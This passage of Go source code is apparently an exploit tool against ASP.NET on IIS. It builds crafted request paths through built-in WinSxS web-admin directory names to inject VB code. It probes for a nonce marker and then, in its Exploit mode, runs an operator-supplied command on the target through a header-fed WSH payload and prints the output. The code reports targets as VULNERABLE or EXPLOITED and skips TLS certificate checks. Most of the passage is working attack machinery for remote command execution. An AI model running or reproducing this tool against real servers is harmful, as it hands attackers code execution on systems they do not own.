	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.17763.1_none_9bfbf6e7dd6e6ae1",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629",
	"amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.26100.1_none_3c6d2502e391e75a",
	"amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.26100.33822_none_d996ec8e4e54847b",
	"amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
	"amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808",
	"amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.17763.1_none_544ec010c8f241db",
}

// carrierArch returns x86, amd64 or arm64 for a carrier directory name.
func carrierArch(name string) string {
	for i := 0; i < len(name); i++ {
		if name[i] == '_' {
			return name[:i]
		}
	}
	return ""
}

// ---------------------------------------------------------------------------
// HTTP client, probe and check

type Options struct {
	Timeout  time.Duration
	Retries  int
	Hostname string
	Scheme   string
	BasePath string
	Output   string

	// Probe options.
	Technique string
	Page      string
	Variants  []string
	Arch      string
	Winsxs    []string
	Depth     int
	Back      int
	Cmd       string
}

type Result struct {
	Target        string
	Status        string
	HTTPStatus    int
	Server        string
	ASPNetVersion string
	Surface       string
	Technique     string
	Carrier       string
	Variant       string
	Machine       string
	Command       string
	CommandOutput string
	Detail        string
	Error         string
	ElapsedMs     int64
}

// Session is a pinned check state for one target: the carrier, variant and
// technique that produced a marker.
type Session struct {
	Target    Target
	Technique string
	Variant   Variant
	Carrier   string
	Path      PathOpts
	Machine   string
}

// Surface returns the short key for the "surface" column, e.g. universal@80.
func (s *Session) Surface() string {
	tech := s.Technique
	if tech == "" {
		tech = "universal"
	}
	return fmt.Sprintf("%s@%d", tech, s.Target.Port)
}

type Runner struct {
	ctx  context.Context
	opt  Options
	hc   *http.Client
	path PathOpts
	vars []Variant
	cars []string
}

func NewRunner(ctx context.Context, opt Options) *Runner {
	tr := &http.Transport{
		Proxy: http.ProxyFromEnvironment,
		DialContext: (&net.Dialer{
			Timeout:   opt.Timeout,
			KeepAlive: 30 * time.Second,
		}).DialContext,
		TLSClientConfig: &tls.Config{
			InsecureSkipVerify: true,
			MinVersion:         tls.VersionTLS10,
		},
		TLSHandshakeTimeout:   opt.Timeout,
		ResponseHeaderTimeout: opt.Timeout,
		DisableCompression:    true,
		MaxIdleConns:          200,
		MaxIdleConnsPerHost:   4,
		IdleConnTimeout:       30 * time.Second,
		ForceAttemptHTTP2:     false,
	}
	hc := &http.Client{
		Transport: tr,
		Timeout:   0,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	r := &Runner{ctx: ctx, opt: opt, hc: hc}
	r.path = defaultPathOpts()
	if opt.Depth > 0 {
		r.path.Depth = opt.Depth
	}
	r.path.Back = opt.Back
	if opt.Page != "" {
		r.path.Page = opt.Page
	}
	r.vars = probeVariants(opt)
	r.cars = selectedCarriers(opt)
	return r
}

// probeVariants resolves -variant into the variant walk order.
func probeVariants(opt Options) []Variant {
	names := opt.Variants
	if len(names) == 0 {
		names = []string{"plain"}
	}
	seen := map[string]bool{}
	var out []Variant
	for _, n := range names {
		n = strings.ToLower(strings.TrimSpace(n))
		if seen[n] {
			continue
		}
		seen[n] = true
		if v, ok := variants[n]; ok {
			out = append(out, v)
		}
	}
	if len(out) == 0 {
		out = []Variant{variants["plain"]}
	}
	return out
}

// selectedCarriers applies -winsxs and -arch to the built-in list.
func selectedCarriers(opt Options) []string {
	if len(opt.Winsxs) > 0 {
		return opt.Winsxs
	}
	arch := strings.ToLower(strings.TrimSpace(opt.Arch))
	if arch == "" || arch == "all" || arch == "auto" {
		return carriers
	}
	var out []string
	for _, c := range carriers {
		if carrierArch(c) == arch {
			out = append(out, c)
		}
	}
	return out
}

type probeDiag struct {
	HTTPStatus int
	Server     string
	ASPNet     string
	Detail     string
}

type httpResp struct {
	Status  int
	Headers http.Header
	Body    []byte
}

func isTransportErr(err error) bool {
	if err == nil {
		return false
	}
	if errors.Is(err, context.DeadlineExceeded) || errors.Is(err, context.Canceled) {
		return true
	}
	var ne net.Error
	if errors.As(err, &ne) && ne.Timeout() {
		return true
	}
	var oe *net.OpError
	if errors.As(err, &oe) {
		return true
	}
	return false
}

// sanitizeNetErr strips the request URL (which carries the probe payload)
// from net/http errors.
func sanitizeNetErr(err error) string {
	if err == nil {
		return ""
	}
	var ue *url.Error
	if errors.As(err, &ue) && ue.Err != nil {
		return ue.Op + ": " + ue.Err.Error()
	}
	return err.Error()
}

// doRaw sends rawPath byte-for-byte using URL.Opaque so net/http performs no
// re-encoding or normalization of the probe path.
func (r *Runner) doRaw(t Target, rawPath string, headers map[string]string, timeout time.Duration) (*httpResp, error) {
	if !strings.HasPrefix(rawPath, "/") {
		rawPath = "/" + rawPath
	}
	host := t.Host
	if r.opt.Hostname != "" {
		host = r.opt.Hostname
	}
	if strings.Contains(host, ":") && !strings.HasPrefix(host, "[") {
		host = "[" + host + "]"
	}
	addr := net.JoinHostPort(t.Host, strconv.Itoa(t.Port))
	u := &url.URL{Scheme: t.Scheme, Host: addr, Opaque: rawPath}
	req, err := http.NewRequestWithContext(r.ctx, http.MethodGet, u.String(), nil)
	if err != nil {
		return nil, err
	}
	req.URL = &url.URL{Scheme: t.Scheme, Host: addr, Opaque: rawPath}
	req.Host = host
	req.Header.Set("User-Agent", userAgent)
	req.Header.Set("Accept", "*/*")
	req.Header.Set("Accept-Encoding", "identity")
	req.Header.Set("Connection", "close")
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	if timeout <= 0 {
		timeout = r.opt.Timeout
	}
	ctx, cancel := context.WithTimeout(req.Context(), timeout)
	defer cancel()
	resp, err := r.hc.Do(req.WithContext(ctx))
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	body, rerr := io.ReadAll(io.LimitReader(resp.Body, maxBodyBytes))
	if rerr != nil && len(body) == 0 {
		return nil, rerr
	}
	return &httpResp{Status: resp.StatusCode, Headers: resp.Header.Clone(), Body: body}, nil
}

// request wraps doRaw with retries on transport errors.
func (r *Runner) request(t Target, rawPath string, headers map[string]string, timeout time.Duration) (*httpResp, error) {
	var lastErr error
	for attempt := 0; attempt <= r.opt.Retries; attempt++ {
		if attempt > 0 {
			time.Sleep(time.Duration(150*attempt) * time.Millisecond)
		}
		resp, err := r.doRaw(t, rawPath, headers, timeout)
		if err == nil {
			return resp, nil
		}
		lastErr = err
		if !isTransportErr(err) {
			// HTTP-level oddities are still returned above; only transport
			// failures are retried.
			break
		}
	}
	return nil, lastErr
}

func findHeader(h http.Header, name, needle string) string {
	for k, vs := range h {
		if name != "" && !strings.EqualFold(k, name) {
			continue
		}
		for _, v := range vs {
			if needle == "" || strings.Contains(v, needle) {
				return v
			}
		}
	}
	return ""
}

// pathFor builds the request path for the configured technique.
func (r *Runner) pathFor(technique string, v Variant, carrier, vb string, t Target) (string, error) {
	o := r.path
	o.BasePath = t.BasePath
	return buildRequestPath(technique, v, vb, carrier, o)
}

// Probe walks variants and carriers until a marker comes back.
func (r *Runner) Probe(t Target) (*Session, probeDiag) {
	var d probeDiag
	technique := r.opt.Technique
	if technique == "" || technique == "auto" {
		technique = "universal"
	}
	carrierList := r.cars
	if strings.HasPrefix(technique, "page") {
		carrierList = []string{""}
	}
	statusCounts := map[int]int{}
	hints := map[string]bool{}
	httpSeen := false

	for _, v := range r.vars {
		for _, carrier := range carrierList {
			hdr := "X-" + randLetters(6)
			nonce := randHex(16)
			vb := vbMarker(v, hdr, nonce)
			path, err := r.pathFor(technique, v, carrier, vb, t)
			if err != nil {
				d.Detail = err.Error()
				return nil, d
			}
			resp, err := r.request(t, path, nil, r.opt.Timeout)
			if err != nil {
				if !httpSeen {
					d.Detail = "unreachable: " + sanitizeNetErr(err)
					return nil, d
				}
				continue
			}
			if !httpSeen {
				httpSeen = true
				d.HTTPStatus = resp.Status
				d.Server = resp.Headers.Get("Server")
				d.ASPNet = resp.Headers.Get("X-AspNet-Version")
			}
			statusCounts[resp.Status]++
			if ok, machine := markerCheck(resp, hdr, nonce); ok {
				s := &Session{Target: t, Technique: technique, Variant: v, Carrier: carrier, Machine: machine}
				s.Path = r.path
				s.Path.BasePath = t.BasePath
				if machine == "" {
					s.Machine = "?"
				}
				return s, probeDiag{HTTPStatus: resp.Status, Server: d.Server, ASPNet: d.ASPNet}
			}
			if h := diagHint(resp.Status); h != "" {
				hints[h] = true
			}
		}
	}
	d.Detail = diagSummary(statusCounts, hints)
	return nil, d
}

func markerCheck(resp *httpResp, hdr, nonce string) (bool, string) {
	if v := findHeader(resp.Headers, hdr, nonce); v != "" {
		parts := strings.SplitN(v, "|", 3)
		if len(parts) > 1 {
			return true, parts[1]
		}
		return true, ""
	}
	if strings.Contains(string(resp.Body), nonce) {
		return true, ""
	}
	return false, ""
}

func diagHint(status int) string {
	switch status {
	case 400:
		return "HTTP 400: request rejected (URL segment or filter)"
	case 401, 403:
		return "HTTP 403: access restriction before compilation"
	case 404:
		return "HTTP 404: carrier absent, page missing, or patched"
	case 405:
		return "HTTP 405: method or handler restricted"
	case 500:
		return "HTTP 500: compiler may have run (marker absent), or page failed"
	case 503:
		return "HTTP 503: application pool recycle or overload"
	}
	return ""
}

func diagSummary(counts map[int]int, hints map[string]bool) string {
	if len(counts) == 0 {
		return "no response"
	}
	var codes []int
	for c := range counts {
		codes = append(codes, c)
	}
	sort.Ints(codes)
	var parts []string
	for _, c := range codes {
		parts = append(parts, fmt.Sprintf("%dxx%d", c, counts[c]))
	}
	msg := "no marker (" + strings.Join(parts, " ") + ")"
	var hs []string
	for h := range hints {
		hs = append(hs, h)
	}
	sort.Strings(hs)
	if len(hs) > 0 {
		msg += "; " + strings.Join(hs, "; ")
	}
	return msg
}

// rawRequest sends a payload through the pinned session (technique, carrier
// and variant that produced the marker).
func (r *Runner) rawRequest(s *Session, vb string, headers map[string]string, timeout time.Duration) (*httpResp, error) {
	path, err := buildRequestPath(s.Technique, s.Variant, vb, s.Carrier, s.Path)
	if err != nil {
		return nil, err
	}
	return r.request(s.Target, path, headers, timeout)
}

// Exec runs one command through the injection channel and returns stdout+stderr.
func (r *Runner) Exec(s *Session, cmd string) (string, error) {
	cmdHdr := "X-" + randLetters(6)
	outHdr := "X-" + randLetters(6)
	nonce := randHex(16)
	vb := vbExecWSH(s.Variant, cmdHdr, outHdr, nonce)
	resp, err := r.rawRequest(s, vb, map[string]string{cmdHdr: cmd}, r.opt.Timeout)
	if err != nil {
		return "", err
	}
	if findHeader(resp.Headers, outHdr, nonce) == "" {
		return "", fmt.Errorf("no execution marker (HTTP %d)", resp.Status)
	}
	return decodeOutput(resp.Body), nil
}

func decodeOutput(b []byte) string {
	if len(b) >= 3 && b[0] == 0xEF && b[1] == 0xBB && b[2] == 0xBF {
		b = b[3:]
	}
	return string(b)
}

// Check performs the marker-only probe: no command is executed on the target;
// the injected Shared Sub New only sets a nonce header and writes the nonce
// into the response body.
func (r *Runner) Check(t Target) Result {
	start := time.Now()
	res := Result{Target: t.Addr()}
	s, d := r.Probe(t)
	res.ElapsedMs = time.Since(start).Milliseconds()
	res.HTTPStatus = d.HTTPStatus
	res.Server = d.Server
	res.ASPNetVersion = d.ASPNet

	if s == nil {
		if strings.HasPrefix(d.Detail, "unreachable") {
			res.Status = "ERROR"
			res.Error = strings.TrimPrefix(d.Detail, "unreachable: ")
			res.Detail = "unreachable"
		} else {
			res.Status = "NOT_VULNERABLE"
			res.Detail = d.Detail
		}
		return res
	}
	res.Status = "VULNERABLE"
	res.Surface = s.Surface()
	res.Technique = s.Technique
	res.Carrier = s.Carrier
	res.Variant = s.Variant.Name
	res.Machine = s.Machine
	res.Detail = "execution marker confirmed"
	return res
}

// Exploit confirms the marker and then runs one command on the target.
func (r *Runner) Exploit(t Target, cmd string) Result {
	start := time.Now()
	res := Result{Target: t.Addr(), Command: cmd}
	s, d := r.Probe(t)
	res.HTTPStatus = d.HTTPStatus
	res.Server = d.Server
	res.ASPNetVersion = d.ASPNet

	if s == nil {
		res.ElapsedMs = time.Since(start).Milliseconds()
		if strings.HasPrefix(d.Detail, "unreachable") {
			res.Status = "ERROR"
			res.Error = strings.TrimPrefix(d.Detail, "unreachable: ")
			res.Detail = "unreachable"
		} else {
			res.Status = "NOT_VULNERABLE"
			res.Detail = d.Detail
		}
		return res
	}
	res.Surface = s.Surface()
	res.Technique = s.Technique
	res.Carrier = s.Carrier
	res.Variant = s.Variant.Name
	res.Machine = s.Machine
	res.Status = "EXPLOITED"
	res.Detail = "execution marker confirmed"

	out, err := r.Exec(s, cmd)
	res.ElapsedMs = time.Since(start).Milliseconds()
	if err != nil {
		res.Status = "PARTIAL"
		res.Error = "cmd: " + err.Error()
		return res
	}
	res.CommandOutput = out
	return res
}

// ---------------------------------------------------------------------------
// Output

type palette struct {
	reset, bold, dim, red, green, yellow, cyan string
}

// hasNoColorArg reports whether -no-color was passed, so the banner is
// rendered before flag parsing without emitting ANSI there.
func hasNoColorArg(argv []string) bool {
	for _, a := range argv {
		if a == "-no-color" || a == "--no-color" {
			return true
		}
	}
	return false
}

func colorEnabled(noColor bool) bool {
	if noColor || os.Getenv("NO_COLOR") != "" {
		return false
	}
	fi, err := os.Stdout.Stat()
	if err != nil || fi.Mode()&os.ModeCharDevice == 0 {
		return false
	}
	if runtime.GOOS == "windows" {
		return os.Getenv("WT_SESSION") != "" || os.Getenv("TERM") != "" ||
			os.Getenv("ConEmuANSI") == "ON" || os.Getenv("ANSICON") != ""
	}
	return true
}

func newPalette(noColor bool) palette {
	if noColor {
		return palette{}
	}
	return palette{
		reset:  "\033[0m",
		bold:   "\033[1m",
		dim:    "\033[2m",
		red:    "\033[31m",
		green:  "\033[32m",
		yellow: "\033[33m",
		cyan:   "\033[36m",
	}
}

// sanitizeTerminal strips control characters from remote-supplied text.
func sanitizeTerminal(s string) string {
	return strings.Map(func(r rune) rune {
		if r == '\n' || r == '\r' || r == '\t' {
			return ' '
		}
		if r < 0x20 || r == 0x7f {
			return -1
		}
		return r
	}, s)
}

// snippet strips control characters and truncates long values for one-line
// terminal output.
func snippet(s string, max int) string {
	s = sanitizeTerminal(s)
	s = strings.Join(strings.Fields(s), " ")
	if len(s) > max {
		s = s[:max] + "..."
	}
	return s
}

func formatLine(pal palette, res Result) string {
	tag, color := "?", pal.cyan
	switch res.Status {
	case "VULNERABLE", "EXPLOITED":
		tag, color = "+", pal.green
	case "PARTIAL":
		tag, color = "!", pal.yellow
	case "NOT_VULNERABLE":
		tag, color = "-", pal.dim
	case "ERROR":
		tag, color = "!", pal.red
	}
	target := res.Target
	if len(target) < 24 {
		target += strings.Repeat(" ", 24-len(target))
	}
	targetColor := ""
	if res.Status == "VULNERABLE" || res.Status == "EXPLOITED" {
		targetColor = pal.bold + pal.green
	}
	var b strings.Builder
	fmt.Fprintf(&b, "%s[%s]%s %s%s%s %s%s%s", pal.bold, tag, pal.reset, targetColor, target, pal.reset, color, res.Status, pal.reset)
	add := func(k, v string) {
		if v == "" {
			return
		}
		fmt.Fprintf(&b, " %s%s=%s%s%s%s", pal.dim, k, pal.reset, pal.cyan, snippet(v, 220), pal.reset)
	}
	add("surface", res.Surface)
	add("machine", res.Machine)
	add("carrier", res.Carrier)
	add("variant", res.Variant)
	if res.HTTPStatus != 0 {
		add("http", fmt.Sprintf("%d", res.HTTPStatus))
	}
	add("server", res.Server)
	if res.Status == "ERROR" {
		add("error", res.Error)
	} else {
		add("detail", res.Detail)
	}
	return b.String()
}

// writeResultTxt renders the result as readable key: value lines.
func writeResultTxt(res Result) string {
	var b strings.Builder
	line := func(k, v string) {
		if v == "" {
			return
		}
		fmt.Fprintf(&b, "%-15s %s\n", k+":", strings.TrimSpace(sanitizeTerminal(v)))
	}
	line("target", res.Target)
	line("status", res.Status)
	if res.HTTPStatus != 0 {
		line("http_status", strconv.Itoa(res.HTTPStatus))
	}
	line("server", res.Server)
	line("aspnet_version", res.ASPNetVersion)
	line("surface", res.Surface)
	line("technique", res.Technique)
	line("carrier", res.Carrier)
	line("variant", res.Variant)
	line("machine", res.Machine)
	line("command", res.Command)
	if res.CommandOutput != "" {
		fmt.Fprintf(&b, "%-15s\n%s", "command_output:", formatOutputBlock(res.CommandOutput, "  "))
	}
	line("detail", res.Detail)
	line("error", res.Error)
	line("elapsed_ms", strconv.FormatInt(res.ElapsedMs, 10))
	return b.String()
}

// formatOutputBlock normalizes line endings, removes control characters except
// tabs and indents every line with prefix.
func formatOutputBlock(s, prefix string) string {
	s = strings.ReplaceAll(s, "\r\n", "\n")
	s = strings.ReplaceAll(s, "\r", "\n")
	s = strings.TrimRight(s, "\n")
	var b strings.Builder
	for _, ln := range strings.Split(s, "\n") {
		ln = strings.Map(func(r rune) rune {
			if r == '\t' || (r >= 0x20 && r != 0x7f) {
				return r
			}
			return -1
		}, ln)
		b.WriteString(prefix + ln + "\n")
	}
	return b.String()
}

// report prints the single result, writes it to -o when asked, and prints the
// summary line.
func report(opt Options, pal palette, res Result) error {
	fmt.Println(formatLine(pal, res))
	if res.ASPNetVersion != "" {
		fmt.Printf("      %saspnet%s %s\n", pal.dim, pal.reset, sanitizeTerminal(res.ASPNetVersion))
	}
	if res.Command != "" {
		fmt.Printf("      %scmd%s %s\n", pal.dim, pal.reset, sanitizeTerminal(res.Command))
	}
	if res.CommandOutput != "" {
		fmt.Print(formatOutputBlock(res.CommandOutput, "      "))
	}
	if opt.Output != "" {
		if err := os.WriteFile(opt.Output, []byte(writeResultTxt(res)), 0o600); err != nil {
			return err
		}
		fmt.Printf("%s[*]%s result written to %s\n", pal.cyan, pal.reset, opt.Output)
	}
	fmt.Printf("\n%s-- summary --%s\n", pal.dim, pal.reset)
	fmt.Printf("  target=1  done=1  exploited=%d  vulnerable=%d  partial=%d  not_vulnerable=%d  errors=%d  time=%.1fs\n",
		boolInt(res.Status == "EXPLOITED"), boolInt(res.Status == "VULNERABLE"), boolInt(res.Status == "PARTIAL"),
		boolInt(res.Status == "NOT_VULNERABLE"), boolInt(res.Status == "ERROR"), float64(res.ElapsedMs)/1000)
	return nil
}

func boolInt(b bool) int {
	if b {
		return 1
	}
	return 0
}

// runnerVariants returns the variant list -variant resolves to.
func runnerVariants(opt Options) []Variant { return probeVariants(opt) }

func variantNames(vs []Variant) []string {
	out := make([]string, 0, len(vs))
	for _, v := range vs {
		out = append(out, v.Name)
	}
	return out
}
